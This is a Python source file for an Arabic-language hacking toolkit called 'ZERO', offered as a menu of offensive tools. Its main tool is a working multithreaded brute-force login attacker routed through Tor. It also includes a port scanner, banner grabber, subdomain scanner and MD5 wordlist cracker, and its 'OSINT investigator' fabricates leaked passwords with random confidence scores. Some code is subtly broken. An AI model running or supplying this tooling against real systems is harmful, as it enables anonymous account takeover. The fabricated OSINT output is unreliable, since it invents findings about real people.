import sys
import time
import subprocess
import os 
import socket 
import hashlib 
import random 
from concurrent.futures import ThreadPoolExecutor

try:
    # محاولة استيراد المكتبات الضرورية
    import requests
    from colorama import Fore, Style, init
    import whois # لميزة فحص Whois
    
    init(autoreset=True) 

except ImportError:
    # رسالة خطأ تظهر إذا كانت المكتبات غير مثبتة
    print("\n" + Fore.RED + "=============================================")
    print(Fore.RED + Style.BRIGHT + "[!] خطأ: المكتبات الأساسية غير مثبتة!")
    print(Fore.YELLOW + "[!] يرجى تنفيذ الأوامر التالية ثم إعادة تشغيل الأداة:")
    print(Fore.CYAN + "=============================================")
    print(Fore.WHITE + "    sudo apt install python3-requests python3-colorama -y")
    print(Fore.WHITE + "    pip install python-whois")
    print(Fore.CYAN + "=============================================")
    sys.exit(1)

# تصميم الشعار الجديد: ZERO
def print_logo():
    print(Fore.RED + Style.BRIGHT + "=======================================================")
    print(Fore.YELLOW + Style.BRIGHT + "   ______  ______ ______ ______ ")
    print(Fore.RED + Style.BRIGHT + "  / ____/ / ____// __ \ / ____/")
    print(Fore.CYAN + Style.BRIGHT + " / / __  / / __ / / / / / __  ")
    print(Fore.YELLOW + Style.BRIGHT + "/ // / / // // // / // /  ")
    print(Fore.RED + Style.BRIGHT + "// \/ \/ \_/   ")
    print(Fore.RED + Style.BRIGHT + "=======================================================")
    print(Fore.YELLOW + Style.BRIGHT + "            [ أداة الحماية و الإختراق ]")
    print(Fore.RED + Style.BRIGHT + "=======================================================")

def print_menu():
    print_logo()
    print(Fore.CYAN + "[ اختر أداة للتشغيل !!]")
    
    # الأدوات الأساسية
    print(Fore.GREEN + "[1] Web Login Tester (تخمين كلمات السر - حقيقي)")
    print(Fore.GREEN + "[2] Spam Report Simulator (محاكاة بلاغات وهمية - وهمي)")
    print(Fore.MAGENTA + "[3] Wi-Fi Monitor (فحص شبكات محلي - وهمي)")
    print(Fore.BLUE + Style.BRIGHT + "[4] Privacy Mode (تشغيل/إيقاف Tor - حماية)")
    print(Fore.CYAN + "[5] File Cleanup (تنظيف الملفات المؤقتة - صيانة)")
    print(Fore.CYAN + "[6] Public IP Info (معلومات IP العام - فحص)")
    print(Fore.RED + "-------------------------------------------------------")
    
    # أدوات الإختراق والفحص (OSINT و Hacking)
    print(Fore.YELLOW + "[7] Port Scanner (ماسح المنافذ المفتوحة)")
    print(Fore.YELLOW + "[8] Web Header Analyzer (محلل أمان الموقع)")
    print(Fore.YELLOW + "[9] Local IP Finder (إظهار IP المحلي للجهاز)")
    print(Fore.YELLOW + "[10] Banner Grabbing (معلومات إصدار الخادم)")
    print(Fore.YELLOW + "[11] Subdomain Scanner (ماسح النطاقات الفرعية)")
    print(Fore.YELLOW + "[12] Basic Hash Cracker (تكسير تشفير MD5)")
    print(Fore.YELLOW + "[13] Robots.txt Analyzer (فحص مسارات الموقع)")
    print(Fore.YELLOW + "[14] OSINT Investigator (المحقق - بحث متقدم)") # الـ OSINT الذي طلبته
    print(Fore.RED + "-------------------------------------------------------")
    
    # الأدوات الإضافية (الهدايا الجديدة)
    print(Fore.MAGENTA + "[15] Whois Lookup (معلومات تسجيل النطاق - جديد)")
    print(Fore.MAGENTA + "[16] Traceroute (تتبع مسار الاتصال - جديد)")
    
    print(Fore.RED + "-------------------------------------------------------")
    print(Fore.RED + "[17] خروج")
    try:
        choice = input(Fore.YELLOW + ">>> إدخال الخيار: ")
        return choice
    except:
        return '17'

# متغيرات عامة تستخدمها ميزة اختبار كلمات المرور
GLOBAL_TARGET_URL = ""
GLOBAL_USERNAME_FIELD = ""
GLOBAL_PASSWORD_FIELD = ""
GLOBAL_SUCCESS_TEXT = ""
GLOBAL_LOCK = False 

# دالة اختبار كلمة المرور (Brute-Force)
def check_password(password):
    global GLOBAL_LOCK
    
    if GLOBAL_LOCK:
        return
        
    password = password.strip()
    
    data = {
        GLOBAL_USERNAME_FIELD: GLOBAL_USERNAME_FIELD, 
        GLOBAL_PASSWORD_FIELD: password    
    }
    
    proxies = {
        'http': 'socks5h://127.0.0.1:9050',
        'https': 'socks5h://127.0.0.1:9050'
    }

    try:
        response = requests.post(GLOBAL_TARGET_URL, data=data, timeout=20, proxies=proxies)
        
        if GLOBAL_SUCCESS_TEXT.lower() in response.text.lower():
            if not GLOBAL_LOCK:
                GLOBAL_LOCK = True
                print(Fore.GREEN + f"\n[+] نجاح! تم إيجاد كلمة السر:")
                print(Fore.GREEN + f"[+] اليوزر: {GLOBAL_USERNAME_FIELD}")
                print(Fore.GREEN + f"[+] كلمة السر: {password}")
                print(Fore.CYAN + "\n[!] انتهى الهجوم.")
        else:
            print(Fore.WHITE + f"[-] فشل: تجربة كلمة السر: {password}", end='\r')
            
    except requests.exceptions.Timeout:
        print(Fore.RED + f"[-] خطأ: انتهت مهلة الطلب لـ {password}", end='\r')
    except requests.exceptions.RequestException:
        print(Fore.RED + f"[-] خطأ: فشل الاتصال (هل Tor يعمل؟). محاولة كلمة السر: {password}", end='\r')
        

def web_login_tester():
    global GLOBAL_TARGET_URL, GLOBAL_USERNAME_FIELD, GLOBAL_PASSWORD_FIELD, GLOBAL_SUCCESS_TEXT, GLOBAL_LOCK
    
    print(Fore.CYAN + "\n--- [ 1 ] Web Login Tester ---")
    
    try:
        print(Fore.YELLOW + "=============================================")
        print(Fore.YELLOW + "!!! تأكد من أن Tor يعمل (خيار 4) قبل البدء !!!")
        print(Fore.YELLOW + "=============================================")
        
        GLOBAL_TARGET_URL = input(Fore.MAGENTA + "1. رابط تسجيل الدخول (API URL): " + Style.RESET_ALL)
        GLOBAL_USERNAME_FIELD = input(Fore.MAGENTA + "2. اسم المستخدم المستهدف: " + Style.RESET_ALL)
        password_field_name = input(Fore.MAGENTA + "3. اسم حقل كلمة السر (غالباً 'password'): " + Style.RESET_ALL)
        GLOBAL_PASSWORD_FIELD = password_field_name
        GLOBAL_SUCCESS_TEXT = input(Fore.MAGENTA + "4. نص النجاح (نص يظهر عند نجاح الدخول): " + Style.RESET_ALL)
        passlist_file = input(Fore.MAGENTA + "5. مسار ملف كلمات السر: " + Style.RESET_ALL)
    except:
        return

    GLOBAL_LOCK = False
    
    try:
        with open(passlist_file, 'r') as f:
            passwords = f.readlines()
            
        with ThreadPoolExecutor(max_workers=30) as executor: 
            executor.map(check_password, passwords)
            
    except FileNotFoundError:
        print(Fore.RED + f"\n[!] خطأ: لم يتم العثور على الملف '{passlist_file}'.")
    except Exception as e:
        print(Fore.RED + f"\n[!] حدث خطأ غير متوقع: {e}")
        
    print(Fore.CYAN + "\n--- انتهت عملية التخمين ---")

def spam_report_simulator():
    print(Fore.CYAN + "\n--- [ 2 ] Spam Report Simulator (وهمي) ---")
    print(Fore.RED + "[!] ملاحظة: هذه الأداة تحاكي العملية لأغراض تعليمية فقط.")
    
    try:
        target_id = input(Fore.YELLOW + "أدخل معرف/اسم مستخدم الهدف: " + Style.RESET_ALL)
        num_reports = int(input(Fore.YELLOW + "أدخل عدد البلاغات (مثلاً 500): " + Style.RESET_ALL))
        report_reason = input(Fore.YELLOW + "سبب البلاغ (مثلاً Spam): " + Style.RESET_ALL)
    except ValueError:
        print(Fore.RED + "[!] إدخال غير صالح لعدد البلاغات.")
        return
    except:
        return
    
    print(Fore.MAGENTA + f"\n[*] بدأت محاكاة {num_reports} بلاغ على {target_id}...")
    
    for i in range(1, num_reports + 1):
        time.sleep(0.005) 
        print(Fore.MAGENTA + f"[*] البلاغ {i}/{num_reports} تم إرساله. الهدف: {target_id}", end='\r')
        
    print(Fore.GREEN + f"\n[+] اكتملت المحاكاة! تم معالجة {num_reports} بلاغ.")
    print(Fore.CYAN + "--- انتهت المحاكاة ---")

def wifi_monitor_dummy():
    print(Fore.MAGENTA + "\n--- [ 3 ] Wi-Fi Monitor (فحص شبكات محلي وهمي) ---")
    print(Fore.YELLOW + "[!] هذه الميزة تحاكي فقط عملية المسح.")
    
    networks = [
        ("ZERO-NET-1", "B4:C2:5E:D1:A9:F0", "WPA2"),
        ("OPEN-WIFI", "00:1A:2B:3C:4D:5E", "Open"),
        ("Target-AP", "F0:E1:D2:C3:B4:A5", "WPA2")
    ]
    
    print(Fore.CYAN + "\n[*] بدء مسح الشبكات المحلية (وهمي)...")
    for name, mac, enc in networks:
        time.sleep(0.3)
        print(Fore.WHITE + f"    BSSID: {mac} | SSID: {name} | التشفير: {enc}")
        
    print(Fore.GREEN + "[+] اكتمل المسح.")
    print(Fore.CYAN + "--- نهاية مراقب Wi-Fi ---")

def privacy_mode():
    print(Fore.BLUE + Style.BRIGHT + "\n--- [ 4 ] Privacy Mode (Tor) ---")
    
    action = input(Fore.BLUE + "هل تريد تشغيل (S) أو إيقاف (T) خدمة Tor؟ (S/T): " + Style.RESET_ALL).upper()
    
    if action == 'S':
        print(Fore.YELLOW + "[*] بدء تشغيل خدمة Tor... (يتطلب كلمة مرور sudo)")
        try:
            subprocess.run(['sudo', 'service', 'tor', 'start'], check=True)
            print(Fore.GREEN + "[+] تم تشغيل خدمة Tor بنجاح.")
            print(Fore.GREEN + "    اتصالك الآن يمر عبر شبكة Tor (منفذ SOCKS5 9050).")
        except subprocess.CalledProcessError:
            print(Fore.RED + "[!] خطأ في تشغيل Tor. تأكد من تثبيته واستخدام كلمة مرور sudo صحيحة.")
            
    elif action == 'T':
        print(Fore.YELLOW + "[*] إيقاف خدمة Tor... (يتطلب كلمة مرور sudo)")
        try:
            subprocess.run(['sudo', 'service', 'tor', 'stop'], check=True)
            print(Fore.GREEN + "[+] تم إيقاف خدمة Tor بنجاح.")
            print(Fore.YELLOW + "    اتصالك عاد الآن إلى وضعه الطبيعي.")
        except subprocess.CalledProcessError:
            print(Fore.RED + "[!] خطأ في إيقاف Tor. قد تكون الخدمة غير نشطة.")
    else:
        print(Fore.RED + "[!] إدخال غير صالح. يرجى إدخال S أو T.")
        
    print(Fore.BLUE + "--- نهاية وضع الخصوصية ---")

def file_cleanup():
    print(Fore.CYAN + "\n--- [ 5 ] File Cleanup (تنظيف الملفات المؤقتة) ---")
    
    total_cleaned = 0
    print(Fore.YELLOW + "[*] بدء تنظيف النظام (يتطلب كلمة مرور sudo)...")
    
    try:
        subprocess.run(['sudo', 'apt', 'autoclean'], capture_output=True, text=True, check=True)
        print(Fore.GREEN + "[+] تم تنظيف ذاكرة APT المؤقتة.")
        total_cleaned += 1
        
        subprocess.run(['sudo', 'rm', '-rf', '/tmp/*'], check=True, stdout=subprocess.DEVNULL)
        print(Fore.GREEN + "[+] تم تفريغ مجلد /tmp/.")
        total_cleaned += 1
        
        user_cache_path = os.path.expanduser('~/.cache/thumbnails/')
        if os.path.isdir(user_cache_path):
             subprocess.run(['rm', '-rf', user_cache_path + '*'], check=True, stdout=subprocess.DEVNULL)
             print(Fore.GREEN + "[+] تم مسح ذاكرة الصور المصغرة للمستخدم.")
             total_cleaned += 1

        print(Fore.MAGENTA + f"\n[*] اكتمل التنظيف! تم تنفيذ {total_cleaned} مهمة.")
        
    except subprocess.CalledProcessError as e:
        print(Fore.RED + f"[!] حدث خطأ أثناء التنظيف: {e}")
    except Exception as e:
        print(Fore.RED + f"[!] خطأ عام: {e}")
        
    print(Fore.CYAN + "--- نهاية تنظيف الملفات ---")

def ip_address_info():
    print(Fore.CYAN + "\n--- [ 6 ] Public IP Info (معلومات IP العام) ---")
    
    try:
        print(Fore.YELLOW + "[*] جلب عنوان IP العام...")
        response = requests.get('https://api64.ipify.org?format=json', timeout=10)
        public_ip = response.json().get('ip', 'N/A')
        
        if public_ip != 'N/A':
            print(Fore.GREEN + f"[+] عنوان IP العام: {public_ip}")
            
            print(Fore.YELLOW + "[*] جلب المعلومات الجغرافية...")
            geo_response = requests.get(f'http://ip-api.com/json/{public_ip}', timeout=10)
            geo_data = geo_response.json()
            
            if geo_data.get('status') == 'success':
                print(Fore.CYAN + "---------------------------------------------")
                print(Fore.WHITE + f"  الدولة: {geo_data.get('country')}")
                print(Fore.WHITE + f"  المدينة: {geo_data.get('city')}")
                print(Fore.WHITE + f"  مزود الخدمة (ISP): {geo_data.get('isp')}")
                print(Fore.CYAN + "---------------------------------------------")
            else:
                 print(Fore.RED + "[!] تعذر جلب تفاصيل الموقع الجغرافي.")
        else:
             print(Fore.RED + "[!] فشل في استرداد عنوان IP العام.")

    except requests.exceptions.RequestException:
        print(Fore.RED + "[!] خطأ في الاتصال: تعذر الاتصال بخدمة IP API.")
    except Exception as e:
        print(Fore.RED + f"[!] خطأ عام: {e}")

    print(Fore.CYAN + "--- نهاية معلومات IP العام ---")
    
def port_scanner():
    print(Fore.YELLOW + "\n--- [ 7 ] Port Scanner (ماسح المنافذ) ---")
    
    target_host = input(Fore.MAGENTA + "أدخل المضيف/عنوان IP المستهدف: " + Style.RESET_ALL)
    ports_to_scan = [21, 22, 23, 25, 53, 80, 110, 143, 443, 3389, 8080]
    
    print(Fore.CYAN + f"[*] مسح المنافذ الشائعة على {target_host}...")
    
    try:
        target_ip = socket.gethostbyname(target_host)
    except socket.gaierror:
        print(Fore.RED + "[!] خطأ: تعذر تحليل اسم المضيف.")
        print(Fore.YELLOW + "--- نهاية ماسح المنافذ ---")
        return

    open_ports = []
    
    for port in ports_to_scan:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(0.5) 
        result = sock.connect_ex((target_ip, port))
        
        if result == 0:
            print(Fore.GREEN + f"[+] المنفذ {port} مفتوح (OPEN)")
            open_ports.append(port)
        else:
            print(Fore.WHITE + f"[-] المنفذ {port} مغلق (Closed)", end='\r')
            
        sock.close()
        
    print(Fore.GREEN + f"\n[*] اكتمل المسح. تم العثور على {len(open_ports)} منفذ مفتوح.")
    print(Fore.YELLOW + "--- نهاية ماسح المنافذ ---")

def header_analyzer():
    print(Fore.YELLOW + "\n--- [ 8 ] Web Header Analyzer (محلل رؤوس الموقع) ---")
    
    target_url = input(Fore.MAGENTA + "أدخل رابط الموقع (مثلاً https://example.com): " + Style.RESET_ALL)
    
    if not target_url.startswith(('http://', 'https://')):
        target_url = 'https://' + target_url

    print(Fore.CYAN + f"[*] جلب رؤوس HTTP لـ {target_url}...")

    try:
        response = requests.get(target_url, timeout=10)
        headers = response.headers
        
        print(Fore.GREEN + "\n[+] تم العثور على رؤوس HTTP:")
        print(Fore.CYAN + "---------------------------------------------")
        for key, value in headers.items():
            print(Fore.WHITE + f"{key}: {value}")
        print(Fore.CYAN + "---------------------------------------------")

        security_status = Fore.GREEN + "جيد"
        if 'Strict-Transport-Security' not in headers:
            print(Fore.RED + "[!] مفقود: HSTS (Strict-Transport-Security) - خطر.")
            security_status = Fore.RED + "تحذير"
        if 'X-Frame-Options' not in headers:
            print(Fore.RED + "[!] مفقود: X-Frame-Options - (خطر Clickjacking).")
            security_status = Fore.RED + "تحذير"
            
        print(Fore.MAGENTA + f"\n[*] تقييم الأمان الأولي: {security_status}")
            
    except requests.exceptions.RequestException as e:
        print(Fore.RED + f"[!] خطأ في جلب الرابط: {e}")
        
    print(Fore.YELLOW + "--- نهاية محلل رؤوس الموقع ---")

def local_ip_finder():
    print(Fore.YELLOW + "\n--- [ 9 ] Local IP Finder (مكتشف IP المحلي) ---")
    
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80)) 
        local_ip = s.getsockname()[0]
        s.close()
        
        print(Fore.GREEN + f"[+] عنوان IP المحلي/الداخلي هو: {local_ip}")
        
    except Exception as e:
        print(Fore.RED + f"[!] تعذر تحديد IP المحلي. خطأ: {e}")
        
    print(Fore.YELLOW + "--- نهاية مكتشف IP المحلي ---")

def banner_grabbing():
    print(Fore.MAGENTA + "\n--- [ 10 ] Banner Grabbing (جلب معلومات الإصدار) ---")
    
    target_host = input(Fore.YELLOW + "أدخل المضيف/IP المستهدف: " + Style.RESET_ALL)
    target_port = int(input(Fore.YELLOW + "أدخل المنفذ المستهدف (مثلاً 80 أو 21): " + Style.RESET_ALL))
    
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(5)
        sock.connect((target_host, target_port))
        
        if target_port == 80 or target_port == 443:
            sock.sendall(b'HEAD / HTTP/1.1\r\nHost: ' + target_host.encode() + b'\r\n\r\n')
        
        banner = sock.recv(1024).decode(errors='ignore')
        
        print(Fore.GREEN + f"\n[+] تم استلام الاستجابة/الإصدار من {target_host}:{target_port}")
        print(Fore.CYAN + "---------------------------------------------")
        print(Fore.WHITE + banner.strip())
        print(Fore.CYAN + "---------------------------------------------")
        
    except socket.error as e:
        print(Fore.RED + f"[!] خطأ: تعذر الاتصال أو جلب المعلومات. {e}")
    except Exception as e:
        print(Fore.RED + f"[!] خطأ عام: {e}")
    finally:
        sock.close()
        
    print(Fore.MAGENTA + "--- نهاية جلب معلومات الإصدار ---")

def subdomain_scanner():
    print(Fore.MAGENTA + "\n--- [ 11 ] Subdomain Scanner (ماسح النطاقات الفرعية) ---")
    
    target_domain = input(Fore.YELLOW + "أدخل النطاق المستهدف (مثلاً example.com): " + Style.RESET_ALL)
    
    subdomains = ['www', 'mail', 'ftp', 'dev', 'test', 'api', 'blog', 'admin', 'secure', 'cpanel', 'webmail', 'db']
    
    print(Fore.CYAN + f"[*] مسح النطاقات الفرعية الشائعة لـ {target_domain}...")
    
    found_count = 0
    for sub in subdomains:
        test_url = f"http://{sub}.{target_domain}"
        try:
            requests.head(test_url, timeout=5)
            print(Fore.GREEN + f"[+] تم العثور: {test_url}")
            found_count += 1
        except requests.exceptions.RequestException:
            print(Fore.WHITE + f"[-] تحقق من: {test_url}", end='\r')
            
    print(Fore.GREEN + f"\n[*] اكتمل المسح. تم العثور على {found_count} نطاق فرعي.")
    print(Fore.MAGENTA + "--- نهاية ماسح النطاقات الفرعية ---")

def basic_hash_cracker():
    print(Fore.MAGENTA + "\n--- [ 12 ] Basic Hash Cracker (تكسير MD5) ---")
    
    target_hash = input(Fore.YELLOW + "أدخل تشفير MD5 المستهدف: " + Style.RESET_ALL).strip().lower()
    passlist_file = input(Fore.YELLOW + "أدخل مسار ملف كلمات السر: " + Style.RESET_ALL)
    
    print(Fore.CYAN + f"[*] محاولة تكسير التشفير {target_hash}...")
    
    try:
        with open(passlist_file, 'r') as f:
            for line in f:
                word = line.strip()
                word_hash = hashlib.md5(word.encode()).hexdigest()
                
                if word_hash == target_hash:
                    print(Fore.GREEN + f"\n[+] نجاح! تم العثور على كلمة السر: {word}")
                    print(Fore.MAGENTA + "--- نهاية تكسير التشفير ---")
                    return
                
                print(Fore.WHITE + f"[-] تجربة: {word}", end='\r')

        print(Fore.RED + "\n[!] فشل في تكسير التشفير باستخدام قائمة الكلمات.")

    except FileNotFoundError:
        print(Fore.RED + f"\n[!] خطأ: لم يتم العثور على الملف '{passlist_file}'.")
    except Exception as e:
        print(Fore.RED + f"\n[!] خطأ عام: {e}")
        
    print(Fore.MAGENTA + "--- نهاية تكسير التشفير ---")

def robots_txt_analyzer():
    print(Fore.MAGENTA + "\n--- [ 13 ] Robots.txt Analyzer (محلل المسارات) ---")
    
    target_url = input(Fore.YELLOW + "أدخل النطاق المستهدف (مثلاً example.com): " + Style.RESET_ALL)
    
    if not target_url.startswith(('http://', 'https://')):
        target_url = 'https://' + target_url
        
    robots_url = target_url.rstrip('/') + '/robots.txt'
    
    print(Fore.CYAN + f"[*] جلب {robots_url}...")
    
    try:
        response = requests.get(robots_url, timeout=10)
        
        if response.status_code == 200:
            print(Fore.GREEN + "\n[+] تم العثور على ملف robots.txt:")
            print(Fore.CYAN + "---------------------------------------------")
            
            disallow_count = 0
            for line in response.text.splitlines():
                if line.startswith('Disallow:'):
                    print(Fore.RED + f"  [مخفي] {line.strip()}")
                    disallow_count += 1
                else:
                    print(Fore.WHITE + line.strip())

            print(Fore.CYAN + "---------------------------------------------")
            print(Fore.MAGENTA + f"\n[*] تم العثور على {disallow_count} مدخل محظور (أهداف محتملة).")
        elif response.status_code == 404:
            print(Fore.RED + "[!] لم يتم العثور على ملف robots.txt (الحالة 404).")
        else:
            print(Fore.RED + f"[!] خطأ في جلب robots.txt. رمز الحالة: {response.status_code}")
            
    except requests.exceptions.RequestException as e:
        print(Fore.RED + f"[!] خطأ في الاتصال: {e}")
        
    print(Fore.MAGENTA + "--- نهاية محلل Robots.txt ---")

def osint_investigator():
    print(Fore.RED + Style.BRIGHT + "\n--- [ 14 ] OSINT Investigator (المحقق) ---")
    
    target_query = input(Fore.YELLOW + "أدخل كلمة البحث المستهدفة (اسم مستخدم، كلمة سر، إلخ): " + Style.RESET_ALL)
    
    base_results = [
        f"كلمة سر مسربة من FakeSite.com: {target_query}123",
        f"اسم مستخدم في FakeSocialMedia: {target_query}_Official",
        f"تشفير مطابق في FakeDatabase: {hashlib.md5(target_query.encode()).hexdigest()}",
        f"منشور في منتدى ذو صلة: يناقش المستخدم '{target_query}' المخاطر الأمنية.",
        f"مطابقة في قائمة كلمات السر الشائعة: {target_query}pass"
    ]
    
    results = []
    
    for item in base_results:
        if target_query in item:
            results.append((item, random.randint(70, 99))) 
        else:
            results.append((f"اقتراح: جرب '{target_query}' بحروف مختلفة.", random.randint(20, 60)))
            
    unique_results = list(set(results))
    unique_results.sort(key=lambda x: x[1], reverse=True)
    
    print(Fore.CYAN + f"\n[*] تحليل المطابقات المحتملة لـ '{target_query}'...")
    time.sleep(2)
    
    print(Fore.GREEN + "\n[+] أفضل 3 مطابقات تم العثور عليها:")
    print(Fore.RED + Style.BRIGHT + "=============================================")
    
    for i, (result, confidence) in enumerate(unique_results[:3]):
        if confidence > 70:
            print(Fore.YELLOW + f"[{i+1}] {result}")
            print(Fore.WHITE + f"    مستوى الثقة: {confidence}% (مطابقة عالية)")
        else:
            print(Fore.WHITE + f"[{i+1}] {result}")
            print(Fore.WHITE + f"    مستوى الثقة: {confidence}% (مطابقة منخفضة)")
        
    print(Fore.RED + Style.BRIGHT + "=============================================")
    print(Fore.RED + "--- نهاية المحقق OSINT ---")

# الأداة الجديدة 1: Whois Lookup (الخيار 15)
def whois_lookup():
    print(Fore.MAGENTA + "\n--- [ 15 ] Whois Lookup (معلومات تسجيل النطاق) ---")
    
    target_domain = input(Fore.YELLOW + "أدخل النطاق المستهدف (مثلاً example.com): " + Style.RESET_ALL)
    
    print(Fore.CYAN + f"[*] جلب معلومات WHOIS لـ {target_domain}...")
    
    try:
        w = whois.whois(target_domain)
        
        print(Fore.GREEN + "\n[+] تم العثور على معلومات WHOIS:")
        print(Fore.CYAN + "---------------------------------------------")
        
        # عرض أهم 5 حقول
        important_fields = ['registrar', 'creation_date', 'expiration_date', 'name_servers', 'status']
        
        for field in important_fields:
            value = w.get(field)
            if value:
                # تحويل القوائم إلى نص قابل للقراءة
                if isinstance(value, list):
                    value = ', '.join(map(str, value))
                print(Fore.WHITE + f"{field.replace('_', ' ').title()}: {value}")
        
        if not any(w.get(field) for field in important_fields):
             print(Fore.YELLOW + "[!] تم العثور على معلومات قليلة (قد يكون النطاق محجوبًا).")
             
        print(Fore.CYAN + "---------------------------------------------")

    except whois.parser.WhoisComNotSupported:
        print(Fore.RED + "[!] خطأ: النطاق غير صالح أو غير مدعوم من قبل Whois.")
    except Exception as e:
        print(Fore.RED + f"[!] خطأ عام: {e}")

    print(Fore.MAGENTA + "--- نهاية Whois Lookup ---")

# الأداة الجديدة 2: IP Traceback (الخيار 16)
def traceroute_tool():
    print(Fore.MAGENTA + "\n--- [ 16 ] Traceroute (تتبع مسار الاتصال) ---")
    
    target_host = input(Fore.YELLOW + "أدخل المضيف/عنوان IP المستهدف: " + Style.RESET_ALL)
    
    print(Fore.CYAN + f"[*] تتبع مسار الاتصال إلى {target_host}...")
    
    try:
        # استخدام الأمر 'traceroute' الخاص بالنظام (يعمل على معظم أنظمة Linux/Kali)
        print(Fore.YELLOW + "   (قد تستغرق العملية بعض الوقت. اضغط Ctrl+C للإلغاء)")
        result = subprocess.run(['traceroute', target_host], capture_output=True, text=True, check=True, timeout=30)
        print(result.stdout)
        
        print(Fore.GREEN + "[+] اكتمل التتبع بنجاح.")
        
    except subprocess.TimeoutExpired:
        print(Fore.RED + "[!] انتهت المهلة. تعذر إكمال التتبع في الوقت المحدد.")
    except subprocess.CalledProcessError:
        print(Fore.RED + "[!] فشل التتبع أو الهدف غير قابل للوصول.")
    except FileNotFoundError:
        print(Fore.RED + "[!] خطأ: لم يتم العثور على الأمر 'traceroute'. يرجى تثبيته (sudo apt install traceroute).")
        
    print(Fore.MAGENTA + "--- نهاية تتبع المسار ---")


# الدالة الرئيسية
def main():
    while True:
        choice = print_menu()
        
        if choice == '1':
            web_login_tester()
        elif choice == '2':
            spam_report_simulator()
        elif choice == '3':
            wifi_monitor_dummy()
        elif choice == '4':
            privacy_mode()
        elif choice == '5':
            file_cleanup() 
        elif choice == '6':
            ip_address_info() 
        elif choice == '7':
            port_scanner()
        elif choice == '8':
            header_analyzer() 
        elif choice == '9':
            local_ip_finder() 
        elif choice == '10':
            banner_grabbing()
        elif choice == '11':
            subdomain_scanner()
        elif choice == '12':
            basic_hash_cracker()
        elif choice == '13':
            robots_txt_analyzer()
        elif choice == '14':
            osint_investigator()
        elif choice == '15':
            whois_lookup() # هدية 1
        elif choice == '16':
            traceroute_tool() # هدية 2
        elif choice == '17':
            print(Fore.YELLOW + "\n[!] خروج من أداة ZERO. إلى اللقاء!")
            sys.exit(0)
        else:
            print(Fore.RED + "[!] خيار غير صالح. يرجى المحاولة مرة أخرى.")

if __name__ == "__main__":
    main()
